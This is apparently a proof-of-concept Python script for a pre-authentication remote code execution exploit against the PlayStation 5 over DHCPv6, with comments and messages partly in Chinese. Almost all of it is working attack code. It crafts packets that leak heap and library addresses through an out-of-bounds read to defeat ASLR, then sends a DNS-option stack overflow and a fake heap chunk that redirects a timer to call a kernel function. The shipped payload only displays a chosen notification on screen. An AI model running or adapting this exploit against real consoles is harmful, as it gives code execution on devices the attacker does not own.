#!/usr/bin/env python3
"""
PS5 DHCPv6 预认证远程代码执行 — Proof of Concept

Demonstrates arbitrary function call with controlled arguments on a stock,
unjailbroken PlayStation 5 经 crafted DHCPv6 packets from the local network.

The exploit chain:
  1. Router Advertisement → PS5 initiates DHCPv6
  2. Oversized Advertise  → 绕过 ASLR (leak libSceNet 基址 address)
  3. Crafted Advertise     → DNS stack overflow → heap unlink →
     timer redirect → dispatcher → sceKernelSendNotificationRequest()

Result: attacker-controlled 通知消息 displayed on the PS5 screen,
proving pre-auth RCE from the network. System remains stable after exploitation.

漏洞详情 used:
  - 越界读取 in IA_NA option parsing (绕过 ASLR)
  - Stack buffer overflow in DNS server address processing (9 options overflow
    16-entry buffer 经 MOVBE indexed store)
  - Missing validation in NetPool_FreeChunk unlink (write-what-where)

Supports Linux, macOS and Windows on any interface / subnet, with or without
a router. See README.md for details.
"""

import argparse
import os
import struct
import sys
import time

from offsets import SCENET as FIRMWARE_OFFSETS
from offsets import LEAK_PATCHED
import netenv
from netenv import (
    IS_WINDOWS, IS_MACOS, IS_LINUX,
    DHCP6_SOLICIT, DHCP6_ADVERTISE, DHCP6_REQUEST, DHCP6_REPLY, DHCP6_RELEASE,
    DHCP6_RELAY_FORW, DHCP6_RELAY_REPL,
    OPT_CLIENTID, OPT_SERVERID, OPT_IA_NA, OPT_IA_ADDR, OPT_STATUS,
    OPT_DNS_SERVERS, DHCP6_CLIENT_PORT, DHCP6_SERVER_PORT, MSG_NAMES,
    dhcp6_option, dhcp6_msg, server_duid, parse_dhcp6, extract_iaid,
    resolve_interface, get_interface_ipv6, get_mac_address,
    create_socket, send_ra, send_pkt, wait_msg, ping_alive,
    add_common_args, init_from_args, discover_target_ip, get_target_ip,
)

DEFAULT_FW = '11.60'
DS_OFF = 0x300
VERBOSE = False


def vprint(*args, **kwargs):
    netenv.vprint(*args, **kwargs)


# ─── 交互 1: ASLR Bypass ──────────────────────────────────────

def load_offsets(fw_version):
    if fw_version not in FIRMWARE_OFFSETS:
        print(f'[-] 未知固件 {fw_version}. '
              f'可用：{", ".join(FIRMWARE_OFFSETS)}')
        sys.exit(1)
    return FIRMWARE_OFFSETS[fw_version]


def craft_oob_advertise(txid, cid, iaid, total_len=2044):
    cid_opt = dhcp6_option(OPT_CLIENTID, cid)
    sid_opt = dhcp6_option(OPT_SERVERID, server_duid())
    non_pad = 4 + len(cid_opt) + len(sid_opt) + 4 + 4 + 8 + 4 + 4 + 8
    pad_data = max(total_len - non_pad, 0)
    ia_data = iaid + struct.pack('>II', 3600, 5400)
    ia_data += struct.pack('>HH', 0xFFFF, pad_data) + b'\x00' * pad_data
    ia_data += struct.pack('>HH', OPT_IA_ADDR, 24)
    ia_data += b'\x20\x01\x0d\xb8\x00\x00\x00\x00'
    return dhcp6_msg(DHCP6_ADVERTISE, txid,
                     cid_opt + sid_opt + dhcp6_option(OPT_IA_NA, ia_data))

def craft_short_reply(txid, cid, iaid, lifetime=3):
    ia_data = iaid + struct.pack('>II', 1, 2)
    ia_data += struct.pack('>HH', OPT_IA_ADDR, 24)
    ia_data += b'\x20\x01\x0d\xb8' + b'\x00' * 12 + b'\x00\x00\x00\x01'
    ia_data += struct.pack('>II', max(lifetime - 1, 1), lifetime)
    opts = dhcp6_option(OPT_CLIENTID, cid)
    opts += dhcp6_option(OPT_SERVERID, server_duid())
    opts += dhcp6_option(OPT_IA_NA, ia_data)
    opts += dhcp6_option(OPT_STATUS, struct.pack('>H', 0))
    return dhcp6_msg(DHCP6_REPLY, txid, opts)

def craft_release_reply(txid, cid, iaid):
    """回复客户端的 Release：确认解绑并清零租约生存时间。"""
    ia_data = iaid + struct.pack('>II', 0, 0)
    ia_data += struct.pack('>HH', OPT_IA_ADDR, 24)
    ia_data += b'\x20\x01\x0d\xb8' + b'\x00' * 12 + b'\x00\x00\x00\x01'
    ia_data += struct.pack('>II', 0, 0)
    opts = dhcp6_option(OPT_CLIENTID, cid)
    opts += dhcp6_option(OPT_SERVERID, server_duid())
    opts += dhcp6_option(OPT_IA_NA, ia_data)
    opts += dhcp6_option(OPT_STATUS, struct.pack('>H', 0))
    return dhcp6_msg(DHCP6_REPLY, txid, opts)


def extract_ia_addr(opts):
    ia = opts.get(OPT_IA_NA, b'')
    pos = 12
    while pos + 4 <= len(ia):
        st = struct.unpack('>H', ia[pos:pos+2])[0]
        sl = struct.unpack('>H', ia[pos+2:pos+4])[0]
        if st == OPT_IA_ADDR and sl >= 24:
            return ia[pos+4:pos+20], struct.unpack('>I', ia[pos+20:pos+24])[0], \
                   struct.unpack('>I', ia[pos+24:pos+28])[0]
        pos += 4 + sl
    return None, 0, 0

def derive_N(addr, pref, valid, fw):
    vprint(f'  [LEAK] 原始 IA_ADDR 字节：{addr.hex()}')
    vprint(f'  [LEAK] Preferred lifetime (raw): 0x{pref:08x}  '
           f'Valid lifetime (raw): 0x{valid:08x}')

    fd_lo = struct.unpack('<I', addr[12:16])[0]
    fd_hi = struct.unpack('<I', struct.pack('>I', pref))[0]
    fd = (fd_hi << 32) | fd_lo
    bk_lo = struct.unpack('<I', struct.pack('>I', valid))[0]
    bk = (fd_hi << 32) | bk_lo

    vprint(f'  [LEAK] fd = 0x{fd:016x}  bk = 0x{bk:016x}')

    # bk 指向本次开机实际生效的接收槽位头：通常 N+buf_hdr，但池分配器会因
    # 主机硬件 / 启动状态 / 网络活动把接收缓冲挪到别的池内偏移（上游实测 12.20
    # 会落在 buf_hdr+0x828；14.40 也可能与 14.00 不同）。N 必须是 n_align 对齐
    # 且落在 n_range，同时 fd 也须落在池内，因此扫描所有满足这些条件的对齐
    # buf_hdr 偏移，优先取 >= 标准 buf_hdr 且最接近的候选（缓冲区只会向后移动）。
    n_lo, n_hi = fw['n_range']
    align = fw['n_align']
    ps, pe = fw['pool_start'], fw['pool_end']
    std_hdr = fw['buf_hdr']

    remainder = bk % align
    candidates = []
    for buf_hdr in range(remainder, pe, align):
        if buf_hdr < ps:
            continue
        N = bk - buf_hdr
        if not (n_lo <= N <= n_hi):
            continue
        fd_off = fd - N
        if ps <= fd_off <= pe:
            before = buf_hdr < std_hdr
            dist = abs(buf_hdr - std_hdr)
            candidates.append((before, dist, N, fd_off, buf_hdr))

    if not candidates:
        vprint(f'  [LEAK] 拒绝：bk=0x{bk:x} fd=0x{fd:x}（无候选 buf_hdr 能产生合法 N）')
        return None, 0

    candidates.sort()
    for i, (bf, d, n, fo, bh) in enumerate(candidates):
        tag = '*' if i == 0 else ' '
        vprint(f'  [LEAK] {tag} 候选：N=0x{n:x}  buf_hdr=0x{bh:x}'
               f'  fd_off=0x{fo:x}  dist=0x{d:x}'
               f'{"  (小于标准偏移)" if bf else ""}')
    _, _, N, fd_off, buf_hdr = candidates[0]
    if len(candidates) > 1:
        print(f'  [LEAK] {len(candidates)} 个候选 — '
              f'选用 buf_hdr=0x{buf_hdr:x}（dist=0x{candidates[0][1]:x}）')
    vprint(f'  [LEAK] VALID: N=0x{N:x}  fd_off=0x{fd_off:x}'
           f'  (buf_hdr=0x{buf_hdr:x})')
    return N, buf_hdr


# ─── 交互 2：代码执行 ───────────────────────────────────

def craft_exploit(N, actual_buf_hdr, txid, cid, iaid, message, fw):
    TMR6 = N + fw['timer_mgr']
    # 接收缓冲的数据区 = 池块头(buf_hdr 实际位置) + 0x18 池块头 + 0x10 缓冲头
    BUF  = N + actual_buf_hdr + 0x28
    DISP = N + fw['dispatcher']
    FUNC = N + fw['sendnotif']
    STRUCT_PTR = BUF + DS_OFF

    opt_cid = dhcp6_option(OPT_CLIENTID, cid)
    opt_sid = dhcp6_option(OPT_SERVERID, server_duid())
    ia_data = iaid + struct.pack('>II', 3600, 5400)
    ia_data += struct.pack('>HH', OPT_IA_ADDR, 24)
    # 全局单播 IA_ADDR（2001:db8::1）。14.00 的 dhcp6_recv 对 OPT_IA_ADDR 的接受
    # 条件要求 (addr[0] & 0xe0) == 0x20；链路本地 fe80:: 会被拒绝，因此
    # PS5 不会接受租约、不会重新设置定时器，拼接的
    # dispatcher 也不会触发。与 craft_oob_advertise 和
    # craft_short_reply 使用的全局地址保持一致。
    ia_data += b'\x20\x01\x0d\xb8' + b'\x00' * 12 + b'\x00\x00\x00\x01'
    ia_data += struct.pack('>II', 300, 600)
    opt_ia = dhcp6_option(OPT_IA_NA, ia_data)
    opt_st = dhcp6_option(OPT_STATUS, struct.pack('>H', 0))
    std_opts = opt_cid + opt_sid + opt_ia + opt_st
    pos = 4 + len(std_opts)

    pad_len = (8 - (pos % 8)) % 8
    opt_pad = dhcp6_option(0x7FFC, b'\x00' * max(pad_len - 4, 0)) \
              if pad_len >= 4 else b''
    pos += len(opt_pad)

    chunk_off = pos + 4
    CHUNK = BUF + chunk_off
    FAKE_USER = CHUNK + 0x18

    t1_off = chunk_off + 56 + 4
    T1 = BUF + t1_off
    nt_off = t1_off + 48 + 4
    NT = BUF + nt_off

    fake_chunk = struct.pack('<QQ', TMR6 - 8, T1)
    fake_chunk += struct.pack('<II', 0, 0)
    fake_chunk += struct.pack('<Q', BUF + 0x600)
    fake_chunk += struct.pack('<Q', BUF + 0x700)
    fake_chunk += struct.pack('<II', 0, 0)
    fake_chunk += b'\x00' * 8
    assert len(fake_chunk) == 56

    timer1 = bytearray(48)
    struct.pack_into('<Q', timer1, 8, NT)
    struct.pack_into('<Q', timer1, 16, 0)
    struct.pack_into('<Q', timer1, 24, DISP)
    struct.pack_into('<Q', timer1, 32, STRUCT_PTR)

    null_tmr = bytearray(48)
    struct.pack_into('<Q', null_tmr, 16, 0xFFFFFFFFFFFFFFFF)

    opt_chunk = dhcp6_option(0x7FFD, fake_chunk)
    opt_t1 = dhcp6_option(0x7FFE, bytes(timer1))
    opt_nt = dhcp6_option(0x7FF0, bytes(null_tmr))

    dns_opts = b''
    for i in range(9):
        if i < 8:
            s1 = (b'\x20\x01\x0d\x20' + struct.pack('>H', i + 1) +
                  b'\x00' * 8 + b'\x00\x01')
            s2 = b'\x00' * 16
        else:
            s1 = (b'\x20\x01\x0d\xb8' + struct.pack('>H', 9) +
                  b'\x00' * 8 + b'\x00\x01')
            lo = FAKE_USER & 0xFFFFFFFF
            hi = (FAKE_USER >> 32) & 0xFFFFFFFF
            s2 = struct.pack('>II', lo, hi) + b'\x00' * 8
        dns_opts += dhcp6_option(OPT_DNS_SERVERS, s1 + s2)

    base_opts = std_opts + opt_pad + opt_chunk + opt_t1 + opt_nt + dns_opts
    base_len = 4 + len(base_opts)
    target_len = DS_OFF + 0x210 + 8
    ext_needed = target_len - base_len
    opt_ext = dhcp6_option(0x7FF1, b'\x00' * (ext_needed - 4)) \
              if ext_needed > 4 else b''

    pkt = bytearray(dhcp6_msg(DHCP6_ADVERTISE, txid, base_opts + opt_ext))

    msg = message.encode() + b'\x00'
    pkt[DS_OFF:DS_OFF + len(msg)] = msg

    struct.pack_into('<I', pkt, DS_OFF + 0x1c0, 0)
    struct.pack_into('<I', pkt, DS_OFF + 0x1d4, 0)
    struct.pack_into('<I', pkt, DS_OFF + 0x1e8, 0)
    struct.pack_into('<I', pkt, DS_OFF + 0x200, 1)
    struct.pack_into('<I', pkt, DS_OFF + 0x204, 3)
    struct.pack_into('<Q', pkt, DS_OFF + 0x208, FUNC)

    return bytes(pkt)


# ─── 主程序 ─────────────────────────────────────────────────────────

def main():
    if not any(a in ('-h', '--help') for a in sys.argv[1:]):
        try:
            import netenv
            _st = netenv.ensure_admin()
        except Exception:
            _st = True
        if _st is None:
            return 0
        if _st is False:
            print('  ! 需要管理员或 ROOT 权限才能发送原始 ICMPv6 报文：'
                  'Windows 请右键「以管理员身份运行」（UAC 弹窗点「是」），'
                  'Linux/macOS 请用 sudo / ROOT 身份运行。')
            return 1
    parser = argparse.ArgumentParser(
        description='PS5 DHCPv6 预认证 RCE 概念验证')
    add_common_args(parser)
    parser.add_argument('--firmware', default=DEFAULT_FW,
                        help=f'PS5 固件版本（默认 {DEFAULT_FW}，可用：{", ".join(FIRMWARE_OFFSETS)}）')
    parser.add_argument('--message', default='DHCPv6 RCE - Pre-Auth Network Only',
                        help='在 PS5 屏幕上显示的通知消息')
    parser.add_argument('-v', '--verbose', action='store_true',
                        help='详细输出：记录每个数据包、RA 发送、泄露推导与耗时')
    parser.add_argument('--ra-interval', type=int, default=2,
                        help='等待 Solicit 期间重发 RA 的间隔秒数（默认 2，0=禁用）')
    parser.add_argument('--leak-only', action='store_true',
                        help='仅执行交互 1 的越界读取测试并打印原始泄露字节，'
                             '无需有效固件偏移量，可用于检测新固件是否存在越界读取漏洞')
    args = parser.parse_args()

    if init_from_args(args, verbose=args.verbose):
        return 0

    fw = load_offsets(args.firmware)

    plat = 'Windows' if IS_WINDOWS else ('macOS' if IS_MACOS else 'Linux')
    print('=' * 64)
    print('  PS5 DHCPv6 预认证远程代码执行')
    print(f'  固件版本 {args.firmware} | {plat} | 无需越狱')
    print('=' * 64)
    if args.firmware in LEAK_PATCHED and not args.leak_only:
        print(f'[!] {args.firmware} 已修补 IA_NA 越界读取（交互 1 的 ASLR 泄漏拿不到 '
              f'Request），完整利用链无法在此固件上完成。')
        print(f'    该固件仅支持漏洞检测：poc.py --firmware {args.firmware} --leak-only -v')
        print('=' * 64)

    vprint(f'  [NET] 固件版本偏移量：{", ".join(f"{k}=0x{v:x}" if isinstance(v, int) else f"{k}={v}" for k, v in fw.items())}')

    target_ip = get_target_ip()
    if target_ip:
        alive = ping_alive(target_ip)
        if not alive:
            print(f'  [!] 无法 Ping 通 {target_ip} — PS5 是否已开机？')
        else:
            vprint(f'  [NET] PS5 at {target_ip} responds to ping')

    sock, ifidx = create_socket()

    ra_iv = args.ra_interval
    print(f'[*] 发送初始 Router Advertisement...')
    ra_ok = send_ra()
    if not ra_ok:
        print('[!] 初始 RA 发送失败 —— PS5 可能不会发起 DHCPv6。')
        print('    仍可手动触发「测试互联网连接」。')
    else:
        print(f'[+] RA 已发送（等待期间每 {ra_iv} 秒重发一次）'
              if ra_iv > 0 else '[+] RA 已发送')

    print('\n>>> 在 PS5 上触发「测试互联网连接」 <<<\n')

    # ── 交互 1: ASLR Bypass ────────────────────────────────────
    N = None
    for attempt in range(15):
        print(f'[*] 交互 1 — 尝试 {attempt + 1}/15: 等待 Solicit...')
        _, txid, opts, src = wait_msg(sock, [DHCP6_SOLICIT],
                                       timeout=30 if attempt == 0 else 12,
                                       ra_interval=ra_iv,
                                       do_arp_scan=args.arp_scan)
        if not txid:
            print(f'[!] 未收到 Solicit (尝试 {attempt + 1})')
            send_ra()
            continue

        cid = opts.get(OPT_CLIENTID, b'')
        iaid = extract_iaid(opts.get(OPT_IA_NA, b''))
        print(f'[+] 收到 Solicit，来自 {src}（IAID={iaid.hex()}, '
              f'CID={cid[:8].hex()}{"..." if len(cid) > 8 else ""})')

        oob_pkt = craft_oob_advertise(txid, cid, iaid)
        vprint(f'  [SEND] OOB Advertise ({len(oob_pkt)}B) to {src}')
        send_pkt(sock, oob_pkt, src, ifidx)

        _, rt, ro, rs = wait_msg(sock, [DHCP6_REQUEST], timeout=5)
        if not rt:
            print(f'[!] 未收到 Request —— PS5 可能忽略了我们的 Advertise')
            continue

        addr, pref, valid = extract_ia_addr(ro)
        if not addr:
            print(f'[!] Request 不含 IA_ADDR —— 无法提取泄露数据')
            vprint(f'  [DBG] IA_NA raw: {ro.get(OPT_IA_NA, b"(missing)").hex()}')
            continue

        if args.leak_only:
            fd_lo = struct.unpack('<I', addr[12:16])[0]
            fd_hi = struct.unpack('<I', struct.pack('>I', pref))[0]
            bk_lo = struct.unpack('<I', struct.pack('>I', valid))[0]
            fd_val = (fd_hi << 32) | fd_lo
            bk_val = (fd_hi << 32) | bk_lo
            print(f'  [LEAK] 原始 IA_ADDR 字节：{addr.hex()}')
            print(f'  [LEAK] pref=0x{pref:08x} valid=0x{valid:08x}')
            print(f'  [LEAK] fd = 0x{fd_val:016x}')
            print(f'  [LEAK] bk = 0x{bk_val:016x}')
            if fd_val > 0x100000000 and bk_val > 0x100000000:
                print(f'  [+] 已确认越界读取 —— 堆指针泄露！')
                delta = fd_val - bk_val if fd_val > bk_val else bk_val - fd_val
                print(f'  [+] fd-bk 差值 = 0x{delta:x}')
            elif fd_val == 0 and bk_val == 0:
                print(f'  [-] 无泄露 —— 数据全零（可能已补丁或堆状态不对）')
            else:
                print(f'  [?] 数值异常 —— 可能需要多次尝试')
            cycle_pkt = craft_short_reply(rt, ro.get(OPT_CLIENTID, b''),
                     extract_iaid(ro.get(OPT_IA_NA, b'')), lifetime=2)
            send_pkt(sock, cycle_pkt, rs, ifidx)
            continue

        N, actual_buf_hdr = derive_N(addr, pref, valid, fw)
        if N is None:
            print(f'[!] 泄露数据被拒绝 —— 发送短 Reply 以轮换堆状态')
            vprint(f'  [HEAP] 回复 1 秒租约，释放/重新分配 PS5 缓冲区')
            cycle_pkt = craft_short_reply(rt, ro.get(OPT_CLIENTID, b''),
                     extract_iaid(ro.get(OPT_IA_NA, b'')), lifetime=1)
            send_pkt(sock, cycle_pkt, rs, ifidx)
            continue

        print(f'[+] 绕过 ASLR：libSceNet 基址 = 0x{N:x}')
        vprint(f'  [LEAK] 接收槽位 buf_hdr=N+0x{actual_buf_hdr:x}，'
               f'数据区 BUF=N+0x{actual_buf_hdr + 0x28:x}')
        reply_pkt = craft_short_reply(rt, ro.get(OPT_CLIENTID, b''),
                 extract_iaid(ro.get(OPT_IA_NA, b'')), lifetime=2)
        vprint(f'  [SEND] 短 Reply（{len(reply_pkt)}B, lifetime=2s) to {rs}')
        send_pkt(sock, reply_pkt, rs, ifidx)
        print(f'[*] 已发送短租约（2 秒）—— 等待重新 Solicit...')
        break

    if args.leak_only:
        print(f'\n[*] 仅泄露模式 —— 跳过交互 2')
        print(f'[*] 共执行 {min(attempt + 1, 15)} 次 OOB 尝试')
        sock.close()
        return 0

    if N is None:
        print('[-] 绕过 ASLR 失败')
        sock.close()
        return 1

    # ── 交互 2：代码执行 ─────────────────────────────────
    print(f'\n[*] 准备利用载荷 (N=0x{N:x}, buf=N+0x{actual_buf_hdr + 0x28:x})...')

    for attempt in range(8):
        if attempt == 2:
            print('\n>>> 再次触发「测试互联网连接」 <<<\n')

        print(f'[*] 交互 2 — 尝试 {attempt + 1}/8: 等待 Solicit...')
        _, txid, opts, src = wait_msg(sock, [DHCP6_SOLICIT],
                                       timeout=15 if attempt == 0 else 10,
                                       ra_interval=ra_iv)
        if not txid:
            print(f'[!] 未收到 Solicit (尝试 {attempt + 1})')
            send_ra()
            continue

        cid = opts.get(OPT_CLIENTID, b'')
        iaid = extract_iaid(opts.get(OPT_IA_NA, b''))
        print(f'[+] 收到 Solicit，来自 {src}')

        pkt = craft_exploit(N, actual_buf_hdr, txid, cid, iaid, args.message, fw)
        vprint(f'  [SEND] 利用 Advertise（{len(pkt)}B) to {src}')
        vprint(f'  [SEND] 载荷目标：timer_mgr=N+0x{fw["timer_mgr"]:x}, '
               f'dispatcher=N+0x{fw["dispatcher"]:x}, '
               f'sendnotif=N+0x{fw["sendnotif"]:x}')
        send_pkt(sock, pkt, src, ifidx)
        print(f'[*] 利用包已发送（{len(pkt)} 字节）')

        wait_msg(sock, [DHCP6_REQUEST], timeout=3)

        print(f'[*] 检查系统稳定性...')
        time.sleep(2)
        target_ip = get_target_ip()
        alive = ping_alive(target_ip) if target_ip else False
        print(f'[*] 系统 {"存活" if alive else "已宕机"}（+2 秒）'
              + ('' if target_ip else '（目标 IP 未知 —— 请传入 --target-ip）'))

        if alive:
            for t in [5, 10]:
                time.sleep(3)
                a = ping_alive(target_ip, timeout=1)
                print(f'[*] 系统 {"存活" if a else "已宕机"}（+{t} 秒）')
                if not a:
                    break

            print('\n' + '=' * 64)
            print(f'  通知消息已发送："{args.message}"')
            print('  查看 PS5 屏幕上的弹窗通知。')
            print('=' * 64)
        else:
            print('[-] 系统崩溃 —— 利用可能失败')
            vprint(f'  [DBG] 利用包大小为 {len(pkt)}B, '
                   f'DS_OFF=0x{DS_OFF:x}')

        break

    sock.close()
    return 0


if __name__ == '__main__':
    sys.exit(main())
